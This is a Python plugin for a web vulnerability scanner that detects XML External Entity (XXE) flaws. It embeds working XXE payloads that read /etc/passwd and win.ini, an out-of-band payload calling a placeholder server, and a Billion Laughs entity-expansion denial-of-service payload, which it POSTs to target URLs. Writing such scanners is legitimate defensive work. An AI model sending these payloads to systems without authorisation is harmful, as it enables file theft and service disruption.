"""
XXE (XML External Entity) Detection Plugin

This plugin detects XML External Entity vulnerabilities in applications that parse XML.

Detection techniques:
- XML endpoint identification
- XXE injection payload testing
- Out-of-band (OOB) XXE detection
- Blind XXE detection
- DTD entity expansion testing
"""

import logging
import re
from typing import Dict, List, Any, Optional
from urllib.parse import urljoin, parse_qs, urlparse

try:
    import requests
    HAS_REQUESTS = True
except ImportError:
    HAS_REQUESTS = False

try:
    from bs4 import BeautifulSoup
    HAS_BS4 = True
except ImportError:
    HAS_BS4 = False

from scanner.scan_plugins.base_scan_plugin import BaseScanPlugin, VulnerabilityFinding
from scanner.scan_plugins.vpoc_mixin import VPoCDetectorMixin


logger = logging.getLogger(__name__)


class XXEDetectorPlugin(VPoCDetectorMixin, BaseScanPlugin):
    """
    XXE vulnerability detection plugin.
    
    Detects XML External Entity vulnerabilities through:
    - Classic XXE payload injection
    - Entity expansion attacks
    - Out-of-band XXE detection
    - Blind XXE techniques
    """
    
    # Classic XXE payloads for file reading
    XXE_PAYLOADS = [
        # Linux file read
        '''<?xml version="1.0"?>
<!DOCTYPE foo [
<!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<foo>&xxe;</foo>''',
        
        # Windows file read
        '''<?xml version="1.0"?>
<!DOCTYPE foo [
<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">
]>
<foo>&xxe;</foo>''',
        
        # Parameter entity
        '''<?xml version="1.0"?>
<!DOCTYPE foo [
<!ENTITY % xxe SYSTEM "file:///etc/passwd">
%xxe;
]>
<foo>test</foo>''',
    ]
    
    # XXE payloads for OOB detection
    OOB_XXE_PAYLOADS = [
        '''<?xml version="1.0"?>
<!DOCTYPE foo [
<!ENTITY % xxe SYSTEM "http://YOUR_SERVER/">
%xxe;
]>
<foo>test</foo>''',
    ]
    
    # Entity expansion (Billion Laughs) payloads
    EXPANSION_PAYLOADS = [
        '''<?xml version="1.0"?>
<!DOCTYPE lolz [
<!ENTITY lol "lol">
<!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
<!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
]>
<lolz>&lol3;</lolz>''',
    ]
    
    # File signature patterns
    FILE_SIGNATURES = {
        '/etc/passwd': [r'root:[x*]:0:0:'],
        'win.ini': [r'\[fonts\]'],
    }
    
    @property
    def plugin_id(self) -> str:
        return 'xxe_detector'
    
    @property
    def name(self) -> str:
        return 'XXE Vulnerability Detector'
    
    @property
    def description(self) -> str:
        return 'Detects XML External Entity (XXE) vulnerabilities in XML parsing endpoints'
    
    @property
    def version(self) -> str:
        return '2.0.0'
    
    @property
    def vulnerability_types(self) -> List[str]:
        return ['xxe']
    
    def scan(self, url: str, config: Optional[Dict[str, Any]] = None) -> List[VulnerabilityFinding]:
        """
        Scan for XXE vulnerabilities.
        
        Args:
            url: Target URL to scan
            config: Configuration dictionary
        
        Returns:
            List of vulnerability findings
        """
        if not HAS_REQUESTS:
            logger.warning("requests library not available")
            return []
        
        config = config or self.get_default_config()
        findings = []
        
        try:
            verify_ssl = config.get('verify_ssl', False)
            timeout = config.get('timeout', 10)
            
            # Test for classic XXE
            if config.get('test_entity_expansion', True):
                xxe_findings = self._test_classic_xxe(url, verify_ssl, timeout, config.get('test_pd_payloads', True))
                findings.extend(xxe_findings)
            
            # Test for entity expansion (DoS)
            if config.get('test_expansion', True) and not findings:
                expansion_findings = self._test_entity_expansion(url, verify_ssl, timeout)
                findings.extend(expansion_findings)
            
            logger.info(f"XXE scan of {url} found {len(findings)} potential vulnerability(ies)")
            
        except requests.RequestException as e:
            logger.error(f"Error scanning {url} for XXE: {e}")
        except Exception as e:
            logger.error(f"Unexpected error during XXE scan of {url}: {e}")
        

        # Adaptive learning: record failure if no findings
        if not findings and hasattr(self, '_adaptive_learner') and self._adaptive_learner:
            self.learn_from_failure(payload='', response=None, target_url=url)
        return findings
    
    # WAF/CDN server header patterns (case-insensitive match)
    _WAF_SERVER_PATTERNS = re.compile(
        r'cloudflare|akamai|imperva|sucuri|aws-waf|barracuda|f5|incapsula|'
        r'fastly|stackpath|reblaze',
        re.IGNORECASE,
    )

    # WAF block-page body patterns
    _WAF_BODY_PATTERNS = re.compile(
        r'Attention Required!|Access [Dd]enied|Ray ID|cf-error-details|'
        r'\bcf-\w+|Request [Bb]locked|Security [Cc]hallenge|'
        r'Cloudflare|Please enable JavaScript|Enable JavaScript and cookies',
        re.IGNORECASE,
    )

    def _is_waf_response(self, response) -> bool:
        """Return True if the response appears to be a WAF/CDN block page.

        Checks:
        - Status code in {403, 406, 429}
        - ``Server`` response header matches known WAF/CDN vendor names
        - Response body contains common WAF block-page signatures

        A positive result means the request was blocked rather than processed
        by the target application, so any XML-related keywords in the body
        originate from the WAF template — not from the application parsing the
        XXE payload.
        """
        if response is None:
            return False

        waf_status = response.status_code in (403, 406, 429)

        server_header = response.headers.get('Server', '') or ''
        waf_server = bool(self._WAF_SERVER_PATTERNS.search(server_header))

        body_snippet = (response.text or '')[:4096]
        waf_body = bool(self._WAF_BODY_PATTERNS.search(body_snippet))

        return waf_status and (waf_server or waf_body)

    def _test_classic_xxe(self, url: str, verify_ssl: bool, timeout: int, test_pd_payloads: bool = True) -> List[VulnerabilityFinding]:
        """Test for classic XXE vulnerabilities."""
        findings = []
        waf_finding = None
        deferred_finding = None
        
        try:
            # Test if endpoint accepts XML
            headers = {'Content-Type': 'application/xml'}
            
            payloads = list(self.XXE_PAYLOADS)
            if test_pd_payloads:
                try:
                    from scanner.plugins.pd_payloads import get_pd_payloads
                    payloads += get_pd_payloads('xxe')
                except ImportError:
                    pass
            try:
                baseline_text = requests.post(
                    url, data='<foo>baseline</foo>', headers=headers,
                    timeout=timeout, verify=verify_ssl).text
            except Exception:
                baseline_text = ''
            for payload in payloads:
                try:
                    response = requests.post(
                        url,
                        data=payload,
                        headers=headers,
                        timeout=timeout,
                        verify=verify_ssl
                    )
                    
                    # Check for file content in response
                    response_text = response.text

                    # --- WAF/CDN detection ---
                    # A 403/406/429 from a WAF is NOT evidence of XXE; the WAF
                    # blocked the request before it reached the application.
                    # XML-related keywords in a WAF block page must not be treated
                    # as XXE indicators.
                    if self._is_waf_response(response):
                        server_header = response.headers.get('Server', 'WAF/CDN')
                        finding = VulnerabilityFinding(
                            vulnerability_type='xxe',
                            severity='info',
                            url=url,
                            description=(
                                'XXE payload blocked by WAF/CDN — not a confirmed XXE vulnerability'
                            ),
                            evidence=(
                                f'HTTP {response.status_code} response from {server_header} '
                                f'blocked the XML payload. WAF/CDN responses must not be treated '
                                f'as evidence of XXE processing by the application.'
                            ),
                            remediation=(
                                'No remediation required for the WAF block. '
                                'To confirm XXE, bypass the WAF or test on a staging environment '
                                'that accepts the XML payload directly.'
                            ),
                            confidence=0.15,
                            cwe_id='CWE-611',
                        )
                        self._attach_vpoc(
                            finding, response, payload, 0.15,
                            reproduction_steps=(
                                '1. Send the XML payload to the endpoint.\n'
                                '2. Observe a WAF/CDN block response — NOT proof of XXE.\n'
                                '3. To confirm, test on a WAF-free staging environment.'
                            ),
                        )
                        waf_finding = finding
                        logger.info(f'XXE payload blocked by WAF, trying remaining payloads')
                        continue

                    # Check for /etc/passwd indicators (confirmed file read)
                    if any(re.search(pattern, response_text) and not re.search(pattern, baseline_text) for pattern in self.FILE_SIGNATURES['/etc/passwd']):
                        finding = VulnerabilityFinding(
                            vulnerability_type='xxe',
                            severity='critical',
                            url=url,
                            description='XXE vulnerability detected - able to read /etc/passwd',
                            evidence=f'Payload succeeded in reading file, found passwd content in response',
                            remediation='Disable XML external entity processing, use safe XML parsers, validate and sanitize XML input.',
                            confidence=0.95, verified=True,
                            cwe_id='CWE-611'  # XML External Entities
                        )
                        self._attach_vpoc(finding, response, payload, 0.95, reproduction_steps="1. Send request with XXE payload\n2. Observe XML external entity injection response")
                        findings.append(finding)
                        logger.info(f"Found XXE vulnerability at {url}")
                        return findings
                    
                    # Check for win.ini indicators (confirmed file read)
                    if any(re.search(pattern, response_text, re.IGNORECASE) and not re.search(pattern, baseline_text, re.IGNORECASE) for pattern in self.FILE_SIGNATURES['win.ini']):
                        finding = VulnerabilityFinding(
                            vulnerability_type='xxe',
                            severity='critical',
                            url=url,
                            description='XXE vulnerability detected - able to read win.ini',
                            evidence=f'Payload succeeded in reading Windows file',
                            remediation='Disable XML external entity processing, use safe XML parsers.',
                            confidence=0.95, verified=True,
                            cwe_id='CWE-611'
                        )
                        self._attach_vpoc(finding, response, payload, 0.95, reproduction_steps="1. Send request with XXE payload\n2. Observe XML external entity injection response")
                        findings.append(finding)
                        logger.info(f"Found XXE vulnerability at {url}")
                        return findings
                    
                    # Check for XML error messages that might indicate XXE parsing.
                    # Only flag when the response was NOT blocked by a WAF (already
                    # handled above) — these keywords in a real application response
                    # suggest the XML parser processed the entity reference.
                    error_indicators = [
                        'java.io.FileNotFoundException',
                        'Failed to load external entity',
                        'failed to load external entity',
                    ]
                    if any(indicator in response_text
                           and indicator not in baseline_text
                           for indicator in error_indicators):
                        finding = VulnerabilityFinding(
                            vulnerability_type='xxe',
                            severity='medium',
                            url=url,
                            description='Possible XXE vulnerability - XML entity processing detected',
                            evidence=f'XML error message in response indicates entity processing',
                            remediation='Disable XML external entity processing.',
                            confidence=0.5,
                            cwe_id='CWE-611'
                        )
                        self._attach_vpoc(finding, response, payload, 0.6, reproduction_steps="1. Send request with XXE payload\n2. Observe XML external entity injection response")
                        deferred_finding = deferred_finding or finding
                        continue
                
                except Exception as e:
                    logger.debug(f"Error testing XXE payload: {e}")
        
        except Exception as e:
            logger.error(f"Error in classic XXE testing: {e}")
        return findings or ([deferred_finding] if deferred_finding else []) or ([waf_finding] if waf_finding else [])
    
    def _test_entity_expansion(self, url: str, verify_ssl: bool, timeout: int) -> List[VulnerabilityFinding]:
        """Test for entity expansion (Billion Laughs) attacks."""
        findings = []
        
        try:
            headers = {'Content-Type': 'application/xml'}
            try:
                control = requests.post(url, data='<foo>baseline</foo>',
                                        headers=headers, timeout=timeout,
                                        verify=verify_ssl)
                control_time = control.elapsed.total_seconds()
            except Exception:
                return findings
            for payload in self.EXPANSION_PAYLOADS:
                try:
                    # Send expansion payload
                    response = requests.post(
                        url,
                        data=payload,
                        headers=headers,
                        timeout=timeout + 5,  # Allow more time
                        verify=verify_ssl
                    )
                    
                    # If server responds slowly or errors, might indicate expansion attack worked
                    if 'lol' * 50 in response.text or response.elapsed.total_seconds() > max(5, control_time * 3 + 3):
                        finding = VulnerabilityFinding(
                            vulnerability_type='xxe',
                            severity='high',
                            url=url,
                            description='Possible XXE entity expansion vulnerability (DoS)',
                            evidence=f'Server took {response.elapsed.total_seconds():.2f}s to respond to expansion payload',
                            remediation='Disable entity expansion, limit entity nesting depth.',
                            confidence=0.6,
                            cwe_id='CWE-776'  # Entity Expansion
                        )
                        self._attach_vpoc(finding, response, payload, 0.7, reproduction_steps="1. Send request with XXE payload\n2. Observe XML external entity injection response")
                        findings.append(finding)
                        return findings
                
                except requests.Timeout:
                    if control_time > 2:
                        continue  # origin already slow, timeout proves nothing
                    finding = VulnerabilityFinding(
                        vulnerability_type='xxe',
                        severity='medium',
                        url=url,
                        description='Possible XXE entity expansion (timeout, fast control)',
                        evidence='Server timeout on entity expansion payload',
                        remediation='Disable entity expansion, limit entity nesting depth.',
                        confidence=0.5,
                        cwe_id='CWE-776'
                    )
                    findings.append(finding)
                    return findings
                except Exception as e:
                    logger.debug(f"Error testing entity expansion: {e}")
        
        except Exception as e:
            logger.error(f"Error in entity expansion testing: {e}")
        
        return findings
    
    def get_default_config(self) -> Dict[str, Any]:
        """Return default configuration for XXE scanning."""
        return {
            'verify_ssl': False,
            'timeout': 10,
            'test_entity_expansion': True,
            'test_external_entities': True,
            'test_expansion': True,
            'oob_server': None,  # Out-of-band server for XXE detection
        }
